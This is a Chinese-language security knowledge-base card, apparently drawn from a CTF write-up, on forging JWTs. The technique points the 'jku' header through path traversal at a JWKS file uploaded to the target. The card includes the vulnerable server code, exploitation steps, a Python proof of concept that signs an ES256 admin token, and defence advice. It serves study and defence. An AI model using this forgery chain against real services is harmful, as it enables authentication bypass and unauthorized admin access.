---
id: web-generic-jwt-jku-local-upload-jwks-es256-forgery
title: JWT jku 指向本地上传目录：无需出网，上传 JWKS 后用配套私钥伪造 ES256 令牌
type: scenario
domain: web
path: web/generic/jwt
technique: jwt-jku-local-path-upload-jwks-forgery
tags:
- jwt
- jku
- jwks
- es256
- file-upload
- path-traversal
- authentication-bypass
- no-egress
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1123
  verified_at: '2026-12-13T06:20:52+08:00'
  notes: 已对照原文全文与23张图核对：verify_token用get_unverified_header取jku、open(fstatic/{jku})读本地JWKS、kid匹配后ECAlgorithm.from_jwk按ES256验签；jku用../uploads/<id>/<file>由上传点落盘JWKS、私钥签{"id":"admin"}、/flag校验user.id==admin后返回flag，均与图文一致；dedup_review对既有远程jku劫持卡的append_scenario理由成立(本卡本地文件无需出网)；无比赛名；未在本机执行PoC
url: /docs/web/generic/jwt/web-generic-jwt-jku-local-upload-jwks-es256-forgery/
draft: false
kb_aliases:
- jku 本地文件路径
- 上传 JWKS 伪造 JWT
- static 路径拼接 jku
- ES256 令牌伪造
- 无出网 JWT 伪造
- get_unverified_header jku
---

## 一句话结论

服务端验签时用 `jwt.get_unverified_header(token)` 取 Header 中的 `jku`，不校验来源就执行 `open(f"static/{jku}")` 读取本地 JWKS、再按 `kid` 匹配公钥做 ES256 验签时，攻击者可以把自制的 JWKS 通过上传功能写到目标本地，jku 用 `../uploads/<id>/<file>` 这样的相对路径指过去，再用对应私钥签发 `{"id":"admin"}` 的令牌即可通过验签；整条链不需要目标能访问攻击者的服务器。

## 原理

- **`jku` 语义**：JWT Header 的 `jku`（JWK Set URL）本应指向一个受信任的 JWKS 地址。服务端若从令牌 Header 自带的 `jku` 加载密钥，就等于让令牌自己声明验签公钥——把密钥来源交给了攻击者。
- **本项目实现**（反编译/源码可见）：
  ```python
  header = jwt.get_unverified_header(token)
  jku = header["jku"]
  with open(f"static/{jku}", "r") as f:
      keys = json.load(f)["keys"]
  kid = header["kid"]
  for key in keys:
      if key["kid"] == kid:
          public_key = jwt.algorithms.ECAlgorithm.from_jwk(key)
          payload = jwt.decode(token.encode(), public_key, algorithms=["ES256"])
          return payload
  ```
  `get_unverified_header` 只解析不验签；`open(f"static/{jku}")` 直接字符串拼接，没有 URL 白名单、没有路径规范化、没有限制只能读固定公钥文件。`jku` 传入 `../uploads/<id>/<文件名>` 时，`static/../uploads/...` 被文件系统规范化到应用内的上传目录。
- **为什么无需出网**：与"jku 指向攻击者 HTTP 服务"的经典打法不同，这里 jku 被当作本地文件路径。目标只要有任意文件上传点（应用本身提供上传/预览/下载功能），攻击者先把 JWKS 写进目标磁盘，再让验签逻辑从磁盘读它即可；目标无法访问外网也不影响利用。
- **为什么能签出有效令牌**：JWKS 内容由攻击者生成——从自己（或题目泄露）的 EC 私钥导出公钥的 `kty/crv/x/y`（`{"keys":[{...,"kid":"<固定值>","alg":"ES256","use":"sig"}]}`），用同一私钥签发 Payload `{"id":"admin"}`；验签端按键 `kid` 找到攻击者公钥，`ECAlgorithm.from_jwk` 还原公钥后验签必然通过。`algorithms=["ES256"]` 只限制算法，不解决密钥来源可控的问题。
- **`kid` 固定**：Header 的 `kid` 必须与上传 JWKS 中某个 key 的 `kid` 完全一致，否则循环匹配不到公钥；把两边写成同一个值即可。

## 触发条件

- 服务端从 JWT Header 的 `jku`（或等价字段）动态加载本地文件作为 JWKS，且路径拼接未规范化/未限定目录。
- 攻击者能把 JWKS 文件写到目标本地（上传点、日志注入、模板写入等），并能预测或获知落盘路径。
- 攻击者拥有与 JWKS 中公钥配对的私钥（附件泄露、前端/仓库泄露、自建密钥对均可）。
- 业务鉴权只检查 Payload 中的身份字段（如 `id == "admin"`），不校验令牌签发者。
- 目标使用非对称算法（示例为 ES256）验签。

## 利用步骤

1. 生成/取得 EC 密钥对，从私钥导出公钥并构造 JWK：`kty=EC`、`crv=P-256`、`x/y` 为 base64url（去掉 `=`），`alg=ES256`、`use=sig`、`kid` 取一个固定值；包成 `{"keys":[jwk]}`。
2. 通过应用的上传功能上传 JWKS 文件（如 `jwks.json`），记录返回的落盘路径/目录（示例为 `uploads/<uuid>/<uuid>`）。
3. 构造 JWT Header：`{"kid": "<同一个固定值>", "jku": "../uploads/<uuid>/<file>"}`；Payload：`{"id": "admin"}`；用私钥按 ES256 签名。
4. 携带令牌访问受保护接口（示例为 Cookie `token=<jwt>` 访问 `/flag`）；服务端 `open("static/../uploads/...")` 读取攻击者 JWKS，按 kid 选中公钥并验签通过。
5. 若路径前缀不同，按目标源码调整 `../` 层数与上传目录相对位置；若 `kid` 过滤，逐个匹配已有 key 的 kid 或让 JWKS 同时包含多个 kid。

## PoC

```python
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.backends import default_backend
import jwt, base64, json

def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

# 1) 从私钥导出公钥 JWK（kid 与 Header 保持一致）
private_key = serialization.load_pem_private_key(open("private.ec.key", "rb").read(), password=None)
pub = private_key.public_key().public_numbers()
jwk = {
    "kty": "EC", "crv": "P-256",
    "x": b64url(pub.x.to_bytes(32, "big")),
    "y": b64url(pub.y.to_bytes(32, "big")),
    "alg": "ES256", "use": "sig",
    "kid": "<固定 kid，与 Header 一致>",
}
json.dump({"keys": [jwk]}, open("jwks.json", "w"))

# 2) 上传 jwks.json 到目标，得到落盘路径 ../uploads/<id>/<file>

# 3) 用私钥签发 admin 令牌，jku 指向本地上传文件
headers = {
    "kid": jwk["kid"],
    "jku": "../uploads/<uuid>/<uploaded_file>",
}
token = jwt.encode({"id": "admin"}, private_key, algorithm="ES256", headers=headers)
print(token)
```

```http
GET /flag HTTP/1.1
Host: target
Cookie: token=<签发好的 JWT>
```

响应返回 flag（原文实测 `id == "admin"` 分支放行）。

## 变体与关联

- **远程 vs 本地 jku**：[[web-generic-jwt-jku-header-hijack]] 覆盖 jku 指向攻击者 HTTP JWKS 的经典形态（需要目标出网）；本卡是同一致命逻辑的本地文件变体，用上传点投递 JWKS，适用于不能出网或无法监听公网的目标。
- 变体：`jku` 拼接支持绝对路径时可直接指向任意可写文件；若 `static/` 前缀固定，用 `../`、`..%2f`、混合斜杠调整；也可把公钥文件藏在上传目录以外的可控落盘点（日志、临时文件）。
- 同族：`jwk` 头内嵌公钥（[[web-generic-jwt-jwk-header-injection]]）、`x5u` 证书链、`kid` 路径穿越（[[web-generic-jwt-kid-absolute-path-source-key-disclosure]]）。
- 边界：服务端从固定配置/可信 JWKS 读取公钥、忽略 Header 中的 `jku`；对 `static/` 拼接做规范化与白名单校验；无上传/写文件能力且目标不能出网时该链不成立。

## 检测与防御

- 忽略令牌 Header 中的 `jku`/`x5u`/`jwk`，只从固定配置或受信任的 JWKS 端点取公钥，并缓存 key 集合。
- 若必须支持 `jku`，使用完整 URL/文件的严格白名单、禁止路径穿越（`getCanonicalPath` 必须位于允许目录内），禁止重定向。
- 上传目录与静态资源目录隔离、禁止验签逻辑读取上传区文件；对 `jku` 含 `../`、绝对路径、跨目录的请求直接拒绝并告警。
- 校验 `kid` 必须对应预置密钥；令牌签发者/受众（iss/aud）也要校验。
